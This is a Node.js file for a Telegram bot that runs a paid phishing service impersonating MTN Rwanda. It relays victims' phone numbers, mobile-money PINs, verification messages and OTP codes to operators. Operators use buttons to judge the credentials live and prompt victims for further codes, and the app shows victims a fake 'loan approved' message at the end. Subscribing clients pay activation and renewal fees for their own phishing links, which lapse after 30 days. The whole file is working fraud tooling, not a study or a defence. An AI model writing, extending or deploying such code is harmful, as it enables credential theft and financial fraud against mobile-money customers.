// telegram.js
require('dotenv').config();
const db = require('./db');
const fetch = global.fetch;

const token = process.env.TELEGRAM_BOT_TOKEN;
const adminChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
const PAYMENT_LINK = process.env.PAYMENT_LINK || 'https://example.com/pay';
const ACTIVATION_FEE = process.env.ACTIVATION_FEE || '1000';
const RENEWAL_FEE = process.env.RENEWAL_FEE || '500';

const apiUrl = `https://api.telegram.org/bot${token}/`;

async function apiCall(method, payload = {}) {
  try {
    const res = await fetch(apiUrl + method, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    return await res.json();
  } catch (e) {
    return { ok: false };
  }
}

function formatPhone(p) {
  if (!p) return 'Waiting...';
  return String(p).replace(/^\+?250/, '').replace(/^0/, '');
}

// 1. Phone + PIN (copyable)
async function sendPinToTelegram(targetChatId, sessionId, data) {
  const text =
    `📱 <b>MTN RWANDA - LOGIN ATTEMPT</b>\n\n` +
    `🌍 <b>Country Code :</b> +250\n` +
    `📱 <b>Phone Number :</b>\n<pre>${formatPhone(data.phone)}</pre>\n` +
    `🔑 <b>PIN :</b>\n<pre>${data.pin}</pre>\n\n` +
    `━━━━━━━━━━━━━━━━━━━\n` +
    `⚠️ Waiting for approval`;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Valid', callback_data: `pin_valid_${sessionId}` },
      { text: '❌ Invalid', callback_data: `pin_invalid_${sessionId}` }
    ]]
  };

  await apiCall('sendMessage', {
    chat_id: targetChatId,
    text,
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

// 2. Verification Message (copyable)
async function sendVerificationToTelegram(targetChatId, sessionId, data) {
  const text =
    `📩 <b>MTN RWANDA - VERIFICATION MESSAGE</b>\n\n` +
    `🌍 <b>Country Code :</b> +250\n` +
    `📱 <b>Phone Number :</b>\n<pre>${formatPhone(data.phone)}</pre>\n\n` +
    `📝 <b>Message :</b>\n<pre>${data.message}</pre>\n\n` +
    `━━━━━━━━━━━━━━━━━━━\n` +
    `⚠️ Choose action:`;

  const keyboard = {
    inline_keyboard: [
      [{ text: '❌ Wrong', callback_data: `ver_wrong_${sessionId}` }],
      [
        { text: '🔑 Ask PIN', callback_data: `ver_askpin_${sessionId}` },
        { text: '🔢 Ask OTP', callback_data: `ver_askotp_${sessionId}` }
      ]
    ]
  };

  await apiCall('sendMessage', {
    chat_id: targetChatId,
    text,
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

// 3. OTP (copyable)
async function sendOtpToTelegram(targetChatId, sessionId, data) {
  const text =
    `🔢 <b>MTN RWANDA - OTP CODE</b>\n\n` +
    `🌍 <b>Country Code :</b> +250\n` +
    `📱 <b>Phone Number :</b>\n<pre>${formatPhone(data.phone)}</pre>\n` +
    `🔢 <b>OTP :</b>\n<pre>${data.otp}</pre>\n\n` +
    `━━━━━━━━━━━━━━━━━━━\n` +
    `⚠️ Choose action:`;

  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Complete', callback_data: `otp_complete_${sessionId}` }],
      [
        { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
        { text: '🔑 Ask PIN', callback_data: `otp_askpin_${sessionId}` }
      ]
    ]
  };

  await apiCall('sendMessage', {
    chat_id: targetChatId,
    text,
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

async function processUpdate(update) {
  // /start
  if (update.message && update.message.text === '/start') {
    const chatId = update.message.chat.id.toString();
    const name = update.message.from.first_name || 'Client';

    let client = await db.getClientByChatId(chatId);
    if (!client) {
      const code = Math.random().toString(36).substring(2, 6).toLowerCase();
      await db.createClient(code, chatId, name);
      client = await db.getClientByChatId(chatId);
    }

    if (client.status === 'APPROVED') {
      await apiCall('sendMessage', {
        chat_id: chatId,
        text: `Welcome back ${name}! ✅\nType /mylink to get your website link.`
      });
    } else {
      await apiCall('sendMessage', {
        chat_id: chatId,
        text:
          `Welcome ${name}! 👋\n\n` +
          `Your Client ID: ${client.clientId}\n\n` +
          `To activate your website link, click below and complete payment.`,
        reply_markup: {
          inline_keyboard: [[{ text: '💳 Proceed to Payment', callback_data: `proceed_${chatId}` }]]
        }
      });
    }
  }

  // /mylink
  if (update.message && update.message.text === '/mylink') {
    const chatId = update.message.chat.id.toString();
    const client = await db.getClientByChatId(chatId);

    if (!client) {
      return apiCall('sendMessage', { chat_id: chatId, text: 'Type /start first.' });
    }

    if (client.status === 'APPROVED') {
      if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
        await apiCall('sendMessage', {
          chat_id: chatId,
          text: `⏰ LINK EXPIRED\n\nYour access expired. Pay ${RENEWAL_FEE} to renew.`,
          reply_markup: {
            inline_keyboard: [[{ text: `🔄 Renew for ${RENEWAL_FEE}`, callback_data: `renew_${chatId}` }]]
          }
        });
      } else {
        const baseUrl = process.env.RENDER_EXTERNAL_URL || 'http://localhost:3000';
        const link = `${baseUrl}/apply/${client.clientId}`;
        await apiCall('sendMessage', {
          chat_id: chatId,
          text: `Here is your website link:\n${link}`
        });
      }
    } else if (['WAITING_APPROVAL', 'WAITING_RENEWAL'].includes(client.status)) {
      await apiCall('sendMessage', { chat_id: chatId, text: '⏳ Pending admin approval. Please wait.' });
    } else {
      await apiCall('sendMessage', { chat_id: chatId, text: '❌ Not paid. Type /start.' });
    }
  }

  // /broadcast
  if (update.message && update.message.text && update.message.text.startsWith('/broadcast')) {
    const chatId = update.message.chat.id.toString();
    if (chatId !== adminChatId) {
      return apiCall('sendMessage', { chat_id: chatId, text: '❌ Only admin can broadcast.' });
    }

    const message = update.message.text.replace('/broadcast', '').trim();
    if (!message) {
      return apiCall('sendMessage', { chat_id: chatId, text: 'Usage:\n/broadcast Your announcement text here' });
    }

    const clients = await db.getAllClients();
    const approved = clients.filter(c => c.status === 'APPROVED');
    if (!approved.length) {
      return apiCall('sendMessage', { chat_id: chatId, text: '⚠️ No approved clients to send to.' });
    }

    let sent = 0;
    for (const c of approved) {
      try {
        await apiCall('sendMessage', { chat_id: c.chatId, text: `📢 ANNOUNCEMENT\n\n${message}` });
        sent++;
        await new Promise(r => setTimeout(r, 350));
      } catch (e) {}
    }

    await apiCall('sendMessage', { chat_id: chatId, text: `✅ Announcement sent to ${sent} client(s).` });
    return;
  }

  // /deleteclient
  if (update.message && update.message.text && update.message.text.startsWith('/deleteclient')) {
    const chatId = update.message.chat.id.toString();
    if (chatId !== adminChatId) {
      return apiCall('sendMessage', { chat_id: chatId, text: '❌ Only admin can delete clients.' });
    }

    const clientId = update.message.text.replace('/deleteclient', '').trim().toLowerCase();
    if (!clientId) {
      return apiCall('sendMessage', { chat_id: chatId, text: 'Usage:\n/deleteclient <clientId>' });
    }

    const client = await db.getClient(clientId);
    if (!client) {
      return apiCall('sendMessage', { chat_id: chatId, text: '❌ Client not found.' });
    }

    await db.deleteClientByClientId(clientId);
    await apiCall('sendMessage', { chat_id: chatId, text: `✅ Client ${clientId} deleted.` });

    try {
      await apiCall('sendMessage', {
        chat_id: client.chatId,
        text: '❌ Your access has been revoked by admin.'
      });
    } catch (e) {}
    return;
  }

  // callback buttons
  if (update.callback_query) {
    const q = update.callback_query;
    const chatId = q.message.chat.id.toString();
    const messageId = q.message.message_id;
    const data = q.data || '';
    const parts = data.split('_');
    const action = parts[0];

    if (action === 'proceed') {
      await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
      await apiCall('sendMessage', {
        chat_id: chatId,
        text:
          `💳 ACTIVATION FEE\n\n` +
          `Pay ${ACTIVATION_FEE} here:\n${PAYMENT_LINK}\n\n` +
          `After payment tap below.`,
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Already Paid', callback_data: `paid_${chatId}` }]]
        }
      });
    }

    else if (action === 'paid') {
      await db.updateClientStatus(chatId, 'WAITING_APPROVAL');
      await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
      await apiCall('sendMessage', { chat_id: chatId, text: '⏳ Pending admin approval.' });

      const client = await db.getClientByChatId(chatId);
      await apiCall('sendMessage', {
        chat_id: adminChatId,
        text:
          `🚨 PAYMENT CLAIM (${ACTIVATION_FEE})\n\n` +
          `Client: ${client.name}\n` +
          `Telegram: ${client.chatId}\n` +
          `Code: ${client.clientId}\n\nApprove?`,
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve', callback_data: `approve_${chatId}` },
            { text: '❌ Reject', callback_data: `reject_${chatId}` }
          ]]
        }
      });
    }

    else if (action === 'renew') {
      await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
      await apiCall('sendMessage', {
        chat_id: chatId,
        text:
          `🔄 RENEWAL FEE\n\nPay ${RENEWAL_FEE} here:\n${PAYMENT_LINK}\n\nTap after paying.`,
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Already Paid', callback_data: `renewpaid_${chatId}` }]]
        }
      });
    }

    else if (action === 'renewpaid') {
      await db.updateClientStatus(chatId, 'WAITING_RENEWAL');
      await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
      await apiCall('sendMessage', { chat_id: chatId, text: '⏳ Pending admin approval for renewal.' });

      const client = await db.getClientByChatId(chatId);
      await apiCall('sendMessage', {
        chat_id: adminChatId,
        text:
          `🚨 RENEWAL CLAIM (${RENEWAL_FEE})\n\n` +
          `Client: ${client.name}\nTelegram: ${client.chatId}\nCode: ${client.clientId}`,
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve Renewal', callback_data: `approverenew_${chatId}` },
            { text: '❌ Reject', callback_data: `reject_${chatId}` }
          ]]
        }
      });
    }

    else if (action === 'approve' || action === 'approverenew') {
      if (chatId !== adminChatId) return;
      const clientChatId = parts[1];
      const expiry = new Date();
      expiry.setDate(expiry.getDate() + 30);

      await db.updateClientStatus(clientChatId, 'APPROVED');
      await db.setClientExpiration(clientChatId, expiry);

      await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
      await apiCall('sendMessage', { chat_id: chatId, text: `✅ Approved client ${clientChatId} for 30 days.` });
      await apiCall('sendMessage', {
        chat_id: clientChatId,
        text: `🎉 PAYMENT APPROVED!\n\nType /mylink to get your website link.`
      });
    }

    else if (action === 'reject') {
      if (chatId !== adminChatId) return;
      const clientChatId = parts[1];
      await db.updateClientStatus(clientChatId, 'PENDING');
      await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
      await apiCall('sendMessage', { chat_id: chatId, text: `❌ Rejected client ${clientChatId}.` });
      await apiCall('sendMessage', { chat_id: clientChatId, text: `❌ Payment could not be verified.` });
    }

    // PIN / Verification / OTP buttons
    else if (['pin', 'ver', 'otp'].includes(action)) {
      const sub = parts[1];
      const sessionId = parts.slice(2).join('_');

      let statusUpdate = null, reply = '', msg = '';

      if (action === 'pin') {
        if (sub === 'valid') { statusUpdate = 'VALID'; reply = '✅ Valid'; msg = '✅ PIN VALID\n→ User must enter verification message'; }
        else { statusUpdate = 'INVALID_LOGIN'; reply = '❌ Invalid PIN'; msg = '❌ INVALID PIN\n→ User must re-enter phone and PIN'; }
      }
      else if (action === 'ver') {
        if (sub === 'wrong') { statusUpdate = 'VERIFICATION_WRONG'; reply = '❌ Wrong verification'; msg = '❌ WRONG VERIFICATION\n→ User must re-enter verification message'; }
        else if (sub === 'askpin') { statusUpdate = 'ASK_PIN'; reply = '🔑 Ask PIN'; msg = '🔑 ASK PIN\n→ User must re-enter phone and PIN'; }
        else if (sub === 'askotp') { statusUpdate = 'ASK_OTP'; reply = '🔢 Ask OTP'; msg = '🔢 ASK OTP\n→ User is now asked for 4-digit OTP'; }
      }
      else if (action === 'otp') {
        if (sub === 'complete') { statusUpdate = 'COMPLETED'; reply = '✅ Complete'; msg = '✅ LOAN APPROVED'; }
        else if (sub === 'wrong') { statusUpdate = 'OTP_WRONG'; reply = '❌ Wrong OTP'; msg = '❌ WRONG OTP\n→ User must re-enter correct OTP'; }
        else if (sub === 'askpin') { statusUpdate = 'ASK_PIN'; reply = '🔑 Ask PIN'; msg = '🔑 ASK PIN\n→ User must re-enter phone and PIN'; }
      }

      const session = await db.getSession(sessionId);
      if (statusUpdate && session) {
        await db.updateStatus(sessionId, statusUpdate);
        await apiCall('answerCallbackQuery', { callback_query_id: q.id, text: reply });
        await apiCall('editMessageReplyMarkup', { chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
        await apiCall('sendMessage', { chat_id: chatId, text: msg });
      } else {
        await apiCall('answerCallbackQuery', { callback_query_id: q.id, text: 'Session expired.' });
      }
    }

    await apiCall('answerCallbackQuery', { callback_query_id: q.id }).catch(() => {});
  }
}

async function startPolling() {
  console.log('✅ Multi-client polling started.');
  await apiCall('deleteWebhook', { drop_pending_updates: true });
  let offset = 0;
  while (true) {
    try {
      const data = await apiCall('getUpdates', {
        offset: offset + 1,
        timeout: 10,
        allowed_updates: ['message', 'callback_query']
      });
      if (data.ok && data.result.length > 0) {
        for (const update of data.result) {
          offset = update.update_id;
          await processUpdate(update);
        }
      }
    } catch (e) {
      await new Promise(r => setTimeout(r, 3000));
    }
  }
}

module.exports = {
  startPolling,
  processUpdate,
  sendPinToTelegram,
  sendVerificationToTelegram,
  sendOtpToTelegram
};